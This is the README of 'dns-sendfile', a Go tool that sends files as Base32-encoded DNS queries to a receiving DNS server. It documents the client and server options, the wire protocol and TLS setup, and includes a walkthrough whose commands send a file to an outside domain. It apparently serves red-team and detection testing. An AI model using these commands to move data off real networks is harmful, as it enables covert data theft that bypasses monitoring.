# dns-sendfile

DNS exfiltration tool: send files over DNS queries (client) and receive them on a DNS server. Uses Base32-encoded labels, FEC (Reed-Solomon), and optional delay for testing DNS exfiltration on test platforms.

This tool can obviously be used for evil, but many other such tools already exist, both as open source projects and as private tools.

## ALPHA QUALITY.

This code is Alpha Quality. It has features that are KNOWN NOT TO WORK RELIABLY.

- Only UDP transport is reasonably tested.
- TCP / DOH / DOT and DOQ all have bugs and may not work.

## Modes

- **Server** (`--server`): Run as a DNS server on UDP/53 and TCP/53 (or `--port`). Receives exfil streams from query names and writes reassembled files to `--outdir`.
- **Client** (default): Read a file, FEC-encode it, and send it as DNS queries under `--domain`. Uses `--dns-server` if set; otherwise uses the system resolver API (the OS generates and sends the DNS packets).

## Server

```text
--server         enable server mode
--outdir DIR     directory to write received files (default: .)
--port N         port to listen on (default: 53)
--serve-dot      also serve DNS over TLS (DoT) on --dot-port; requires --tls-cert and --tls-key
--serve-doh      also serve DNS over HTTPS (DoH) on --doh-port
--serve-doq      also serve DNS over QUIC (DoQ) on --doq-port; requires --tls-cert and --tls-key
--dot-port N     DoT listen port (default: 853)
--doh-port N     DoH listen port (default: 8443)
--doq-port N     DoQ listen port (default: 8853)
--tls-cert FILE  TLS certificate file (for DoT/DoH/DoQ)
--tls-key FILE   TLS key file (for DoT/DoH/DoQ)
--server-ip IP   A or AAAA for zone apex (repeatable); makes the domain functional
--server-ns NS  NS hostname for zone apex, same as parent (repeatable)
--loglevel       data|debug|info|warn|critical (default: info)
```

- For the zone apex (the `--domain` name), the server returns **SOA**, and if configured **NS** and **A/AAAA** (via repeatable `--server-ip` and `--server-ns`). A nameserver should return the same NS records as its parent; set `--server-ns` to match your delegation.
- Responds to A, AAAA, TXT, CNAME with random answers for all other names.
- Overwrites existing files only if they are regular files (not directories or symlinks).
- Rejects filenames containing `..` or path separators.

## Client

```text
--transport T    udp, tcp, dot, doh, or doq (default: udp)
--dns-server A   DNS server hostname or IP (for doh: URL when transport is doh)
--doh-url URL   DoH URL (e.g. https://host/dns-query); used when transport is doh
--domain DOMAIN domain to append to queries (e.g. exfil.example.com)
--file PATH     file to send
--fileid ID     optional transfer ID; default: random 16-char alphanumeric
--port N        DNS server port (default: 53; 853 for dot, 8853 for doq)
--ip4           force IPv4
--ip6           force IPv6
--insecure      skip TLS certificate verification (testing only)
--min-delay MS  min delay between packets (default: 0)
--max-delay MS  max delay between packets (default: 100)
--redundancy K  FEC parity chunks (default: 2)
--labels X      Base32 payload labels per query (default: 1)
--loglevel      data|debug|info|warn|critical (default: info)
```

- Transport: **udp** (default) or **tcp** use plain DNS; **dot** (DNS over TLS, port 853), **doh** (DNS over HTTPS, use `--doh-url` or `--dns-server` as URL), **doq** (DNS over QUIC, port 8853). When transport is udp and `--dns-server` is omitted, the system resolver API is used. For dot/doq use `--insecure` to skip certificate verification (testing only).
- Delay: random delay between each packet in [min-delay, max-delay] ms.

## Protocol (wire)

Query name: `label1.label2....labelX.seqno.fileid.domain`

- **seqno 0**: Header (start sentinel + filename, N, K, total size).
- **seqno 1..N+K**: Data and parity shards (FEC).
- **seqno 4294967295** (max uint32): Tail (end sentinel ENDOFFILE + CRC32 checksum).

Logs go to stdout. Use `--loglevel debug` for packet-level detail, `warn` for CRC failures, `critical` for fatal errors.

## Build and run

```bash
go build -o dns-sendfile .
```

**Static binary**: To build a statically linked executable (no dependency on the system C library), disable cgo:

```bash
CGO_ENABLED=0 go build -o dns-sendfile .
```

This works with all client modes, including the system resolver (Go’s pure Go resolver is used and still reads `/etc/resolv.conf`).

To run the server on port 53 / 80 without root, set the `CAP_NET_BIND_SERVICE` capability on the binary (e.g. `sudo setcap cap_net_bind_service=+ep ./dns-sendfile`).

## Development (pre-commit)

The project uses [prek](https://prek.j178.dev/) with `.pre-commit-config.yaml` to run **go fmt**, **go vet**, and **staticcheck** before each commit.

1. Install [prek](https://prek.j178.dev/installation/) and ensure `staticcheck` is on your PATH (e.g. `go install honnef.co/go/tools/cmd/staticcheck@latest`).
2. Install the git hooks: `prek install -f`
3. Hooks run automatically on `git commit`. To run manually: `prek run` or `prek run --all-files`

The config is compatible with the standard [pre-commit](https://pre-commit.com/) framework; you can use `pre-commit` instead of `prek` if you prefer.

## Getting a Let's Encrypt certificate

DoT, DoH, and DoQ use **name-based certificates**: point a hostname (e.g. `dot.example.com`) at your server and obtain a certificate for that name. The built-in ACME client obtains certificates from Let's Encrypt via HTTP-01.

1. Ensure the hostname has an A/AAAA record pointing to your server and that **port 80** is reachable from the internet (Let's Encrypt will HTTP GET the challenge).
2. Run obtain-cert once (and again before expiry for renewal):

```bash
./dns-sendfile --obtain-cert --acme-domain dot.example.com --tls-cert /path/to/cert.pem --tls-key /path/to/key.pem
```

Optional: `--acme-account-key /path/to/account.key` to persist the ACME account key (created if missing); `--acme-url https://acme-staging-v02.api.letsencrypt.org/directory` for staging; `--acme-port 80` (default).

3. Start the server with the issued cert:

```bash
./dns-sendfile --server --domain exfil.example.com --serve-dot --tls-cert /path/to/cert.pem --tls-key /path/to/key.pem
```

**Renewal**: Re-run the same `--obtain-cert` command periodically (e.g. every 60 days via cron or a systemd timer). It overwrites the cert and key files; restart the server to load the new cert.

**Server**:

```bash
mkdir /tmp/out
# Requires setcap or to be run as root.
./dns-sendfile --server --outdir /tmp/out --port 53
# Doesnt require privileges.
./dns-sendfile --server --outdir /tmp/out --port 12345
```

**Client** (UDP, explicit DNS server):

```bash
./dns-sendfile --dns-server 127.0.0.1 --domain test.local --file /path/to/file --port 12345
```

**Client** (DoT, DNS over TLS):

```bash
./dns-sendfile --transport dot --dns-server 127.0.0.1 --domain test.local --file /path/to/file --port 853 --insecure
```

**Client** (DoH, DNS over HTTPS):

```bash
./dns-sendfile --transport doh --doh-url https://doh.example.com/dns-query --domain test.local --file /path/to/file
```

**Client** (DoQ, DNS over QUIC):

```bash
./dns-sendfile --transport doq --dns-server 127.0.0.1 --domain test.local --file /path/to/file --port 8853 --insecure
```

**Client** (using system resolver):

```bash
./dns-sendfile --domain test.local --file /path/to/file
```

## Full Setup Walkthrough.

On a Linux server running arm64 hardware.

1. Setup DNS as needed.

In my case, I had exfil.fibrecat.org as a subdomain, pointed at my server. I had this in my fibrecat.org zonefile.

```
exfil-zone.fibrecat.org.                NS      exfilserver.fibrecat.org.
exfil-server.fibrecat.org.              A       46.224.208.210
                                        AAAA    2a01:4f8:1c19:fb13::1
```

2. Obtain the correct release binary for your platform from [github releases page](https://github.com/davidgroves/dns-sendfile/releases)

(or compile from source if you want to verify what the code does)

3. Uncompress the binary

```
tar xvzf <filename>
```

4. Set the binary to allow it to bind to privileged ports

Linux only.

```
sudo setcap cap_net_bind_service=+ep ./dns-sendfile-linux-arm64 
```

5. Create the outdir for files to go to.

```
mkdir outdir
```

6. Get a TLS cert 

Note, you need to run this on port 80, if you have a currently running webserver on this system, turn it off.

```
$ ./dns-sendfile-linux-arm64 -obtain-cert --acme-domain dns-sendfile.fibrecat.org --tls-cert tls.crt --tls-key tls.key
time=2026-02-06T16:57:30.958Z level=INFO msg="ACME order created for [dns-sendfile.fibrecat.org]"
time=2026-02-06T16:57:30.959Z level=INFO msg="ACME HTTP-01 server listening on port 80"
time=2026-02-06T16:57:31.437Z level=INFO msg="ACME HTTP-01 challenge accepted for dns-sendfile.fibrecat.org"
time=2026-02-06T16:57:35.232Z level=INFO msg="Certificate written to tls.crt and tls.key"
```

6. Run in DoU only mode, with a running webserver.

```
./dns-sendfile-linux-arm64 --server --domain exfil.fibrecat.org --outdir outdir --webport 12345 --tls-cert tls.crt --tls-key tls.key --loglevel debug
```

7. Run a client, and send a test file.

```
cat > testfile.txt <<EOF
This is a test file.
We will send this over DNS in a second.
Lets just make it a bit longer.
So we know it will take multiple packets in order to send.
Now, lets do it.
EOF

$ ./dns-sendfile --domain exfil.fibrecat.org --file testfile.txt --fileid testfile --transport udp --loglevel debug
time=2026-02-06T17:14:51.387Z level=INFO msg="using system resolver"
time=2026-02-06T17:14:51.388Z level=INFO msg="file transfer fileid=testfile file=testfile.txt"
time=2026-02-06T17:14:51.788Z level=DEBUG msg="sent shard seqno=1"
time=2026-02-06T17:14:52.046Z level=DEBUG msg="sent shard seqno=2"
time=2026-02-06T17:14:52.353Z level=DEBUG msg="sent shard seqno=3"
time=2026-02-06T17:14:52.572Z level=DEBUG msg="sent shard seqno=4"
time=2026-02-06T17:14:52.931Z level=DEBUG msg="sent shard seqno=5"
time=2026-02-06T17:14:53.351Z level=DEBUG msg="sent shard seqno=6"
time=2026-02-06T17:14:53.400Z level=DEBUG msg="sent shard seqno=7"
time=2026-02-06T17:14:53.611Z level=INFO msg="transfer complete fileid=testfile size=169"
```

8. Test by visiting the built in test webserver, in my case at [https://exfil-server.fibrecat.org:12345]

